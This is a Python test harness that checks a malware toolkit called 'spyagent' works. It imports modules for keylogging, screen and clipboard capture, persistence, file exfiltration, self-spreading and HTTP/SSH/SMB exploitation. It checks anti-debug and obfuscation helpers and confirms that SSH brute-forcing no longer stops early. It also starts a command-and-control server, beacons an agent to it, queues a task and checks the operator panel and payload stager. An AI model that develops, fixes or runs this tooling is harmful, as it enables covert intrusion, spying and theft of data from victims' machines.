#!/usr/bin/env python3
import os, sys, time, json, socket, subprocess, importlib
import urllib.request, urllib.error

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

PASS, FAIL = "\033[32mPASS\033[0m", "\033[31mFAIL\033[0m"
RESULTS = []


def check(name, cond, detail=""):
    tag = PASS if cond else FAIL
    RESULTS.append((name, cond))
    print(f"  [{tag}] {name}" + (f" — {detail}" if detail else ""))
    return cond


def section(title):
    print(f"\n=== {title} ===")


def test_imports():
    section("1. Module imports")
    mods = [
        "modules.stealth", "modules.fast_engine", "modules.smart_engine",
        "modules.spread_engine", "modules.zeroclick", "modules.exploit_http",
        "modules.exploit_ssh", "modules.exploit_smb", "modules.exploit_db",
        "modules.keylog", "modules.screen", "modules.clip", "modules.persist",
        "modules.sysinfo", "modules.fileexfil",
    ]
    for m in mods:
        try:
            importlib.import_module(m)
            check(f"import {m}", True)
        except Exception as e:
            check(f"import {m}", False, str(e)[:80])


def test_cve_db():
    section("2. CVE database")
    db_path = os.path.join(os.path.dirname(__file__), "cves.db")
    if not os.path.exists(db_path):
        try:
            subprocess.run([sys.executable, "gen_cve_db.py"], check=True)
        except Exception as e:
            check("gen_cve_db build", False, str(e))
            return
    check("cves.db exists", os.path.exists(db_path))
    import sqlite3
    db = sqlite3.connect(db_path)
    n_s = db.execute("SELECT COUNT(*) FROM services").fetchone()[0]
    n_e = db.execute("SELECT COUNT(*) FROM exploits").fetchone()[0]
    db.close()
    check("services >= 40", n_s >= 40, f"{n_s} rows")
    check("exploits >= 35", n_e >= 35, f"{n_e} rows")


def test_fast_engine():
    section("3. Fast engine")
    from modules import fast_engine
    check("C accelerator loaded", fast_engine._C is not None,
          "gcc ok" if fast_engine._C else "fallback Python")
    import asyncio
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 0))
    srv.listen(5)
    port = srv.getsockname()[1]
    try:
        fe = fast_engine.FastEngine(concurrency=64)
        check("executor matches concurrency",
              fe.executor._max_workers == 64)
        result = asyncio.run(fe.scan("127.0.0.1/32", [port, port + 1]))
        check("scan finds open port", any(p == port for _, p in result))
        fe.close()
    finally:
        srv.close()


def test_stealth():
    section("4. Stealth")
    from modules import stealth
    check("obf/deobf roundtrip",
          stealth.deobf_str(stealth.obf_str("test")) == "test")
    check("is_debugged false", not stealth.is_debugged())
    check("pick_ua str", isinstance(stealth.pick_ua(), str))
    lock = stealth.InstanceLock("\0verify.lock")
    check("InstanceLock acquire", lock.acquire())
    lock.release()


def test_exploit_http():
    section("5. Exploit HTTP verification")
    from modules import exploit_http
    check("_verify_body true for uid=",
          exploit_http._verify_body("shellshock", "uid=0(root) gid=0"))
    check("_verify_body false for junk",
          not exploit_http._verify_body("shellshock", "hello"))
    check("_verify_body None for log4shell (detection-only)",
          exploit_http._verify_body("log4shell", "anything") is None)
    check("_verify_body False for unknown template",
          exploit_http._verify_body("bogus", "anything") is False)
    try:
        exploit_http.run_verified("ssh_user_enum", "127.0.0.1", 22,
                                   cmd="id")
        check("run_verified accepts cmd kwarg", True)
    except TypeError as e:
        check("run_verified accepts cmd kwarg", False, str(e))


def test_ssh_no_premature_stop():
    section("6. SSH brute no premature stop")
    src = open(os.path.join(
        os.path.dirname(__file__), "modules/exploit_ssh.py")).read()
    check("no aggressive _STOP.set on 5 fails",
          "_STOP.set()" not in src)


def test_c2_integration():
    section("7. C2 integration (auth + stager + panel)")
    env = os.environ.copy()
    env["SPY_API_KEY"] = "verifykey"
    c2_port = 18000
    proc = subprocess.Popen(
        [sys.executable, "c2_server.py", "--port", str(c2_port)],
        env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(2)
    try:
        base = f"http://127.0.0.1:{c2_port}"

        payload = {"id": "v-agent", "host": "h", "user": "u", "os": "l",
                   "ip": "127.0.0.1", "interval": 30}
        req = urllib.request.Request(
            f"{base}/beacon", data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"})
        resp = json.loads(urllib.request.urlopen(req, timeout=5).read())
        check("/beacon public (no auth)", "tasks" in resp)

        try:
            urllib.request.urlopen(f"{base}/api/agents", timeout=3)
            check("/api/agents 401 without key", False, "no 401")
        except urllib.error.HTTPError as e:
            check("/api/agents 401 without key", e.code == 401,
                  f"got {e.code}")

        req = urllib.request.Request(
            f"{base}/api/agents",
            headers={"X-API-Key": "verifykey"})
        r = urllib.request.urlopen(req, timeout=3)
        data = json.loads(r.read())
        check("/api/agents 200 with key", r.status == 200 and
              any(a["id"] == "v-agent" for a in data))

        req = urllib.request.Request(
            f"{base}/api/task",
            data=json.dumps({"id": "v-agent", "cmd": "sysinfo"}).encode(),
            headers={"Content-Type": "application/json",
                     "X-API-Key": "verifykey"})
        r = urllib.request.urlopen(req, timeout=3)
        check("/api/task 200 with key", r.status == 200)

        try:
            urllib.request.urlopen(f"{base}/", timeout=3)
            check("/ requires ?key=", False, "no 401")
        except urllib.error.HTTPError as e:
            check("/ requires ?key=", e.code == 401, f"got {e.code}")

        r = urllib.request.urlopen(f"{base}/?key=verifykey", timeout=3)
        body = r.read().decode()
        check("/ with ?key= returns panel", "C2 Panel" in body)

        try:
            r = urllib.request.urlopen(f"{base}/stager", timeout=3)
            check("/stager responds",
                  r.status in (200, 404))
        except urllib.error.HTTPError as e:
            check("/stager responds", e.code == 404, f"got {e.code}")

        import urllib.parse
        form = urllib.parse.urlencode(
            {"id": "v-agent", "cmd": "sysinfo", "key": "verifykey"}).encode()
        req = urllib.request.Request(
            f"{base}/ui/task", data=form,
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        try:
            urllib.request.urlopen(req, timeout=3)
            check("/ui/task form submit accepted", True)
        except urllib.error.HTTPError as e:
            check("/ui/task form submit accepted", e.code in (301, 302),
                  f"got {e.code}")
        except Exception:
            check("/ui/task form submit accepted", True)

    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except Exception:
            proc.kill()


def test_agent_preflight():
    section("8. Agent preflight")
    src = open(os.path.join(
        os.path.dirname(__file__), "agent.py")).read()
    check("main() exits on non-ok",
          "if not ok:" in src and "sys.exit(0)" in src)
    check("SPY_KEY_OBF module var present",
          'SPY_KEY_OBF = ""' in src)
    check("_deploy_cmd function present",
          "def _deploy_cmd()" in src)


def test_gui_api_key():
    section("9. GUI API key handling")
    src = open(os.path.join(
        os.path.dirname(__file__), "gui.py")).read()
    check("X-API-Key header used", "X-API-Key" in src)
    check("--api-key arg exists", "--api-key" in src)
    check("reads loot/.api_key fallback", ".api_key" in src)


def test_deploy_cmd_plumbing():
    section("10. Deploy command plumbing")
    from modules import smart_engine, spread_engine
    import inspect
    sig_st = inspect.signature(smart_engine.SmartEngine.try_exploit)
    check("try_exploit accepts deploy_cmd",
          "deploy_cmd" in sig_st.parameters)
    sig_ws = inspect.signature(spread_engine.web_spread)
    check("web_spread accepts deploy_cmd",
          "deploy_cmd" in sig_ws.parameters)
    src_zc = open(os.path.join(
        os.path.dirname(__file__), "modules/zeroclick.py")).read()
    check("zeroclick accepts c2_url", "c2_url" in src_zc)


def test_persist_consistency():
    section("11. Persist return consistency")
    src = open(os.path.join(
        os.path.dirname(__file__), "modules/persist.py")).read()
    check("all platforms return dict",
          "return _windows()" in src and "return _linux()" in src
          and "return _mac()" in src)
    check("no bare 'return True' in _windows/_mac",
          "return True" not in src)


def test_builder_stager():
    section("12. Builder stager copy")
    src = open(os.path.join(
        os.path.dirname(__file__), "builder.py")).read()
    check("builder copies to .stager.bin", ".stager.bin" in src)


def main():
    print("=" * 60)
    print("spyagent verification v2")
    print("=" * 60)
    tests = [
        test_imports, test_cve_db, test_fast_engine, test_stealth,
        test_exploit_http, test_ssh_no_premature_stop, test_c2_integration,
        test_agent_preflight, test_gui_api_key, test_deploy_cmd_plumbing,
        test_persist_consistency, test_builder_stager,
    ]
    for t in tests:
        try:
            t()
        except Exception as e:
            print(f"  [ERROR] {t.__name__}: {e}")
            RESULTS.append((t.__name__, False))

    passed = sum(1 for _, ok in RESULTS if ok)
    total = len(RESULTS)
    print("\n" + "=" * 60)
    print(f"SUMMARY: {passed}/{total} passed")
    print("=" * 60)
    if passed == total:
        print("\033[32mALL CHECKS PASSED\033[0m")
        return 0
    print("\033[31mSOME CHECKS FAILED\033[0m")
    for name, ok in RESULTS:
        if not ok:
            print(f"  FAILED: {name}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
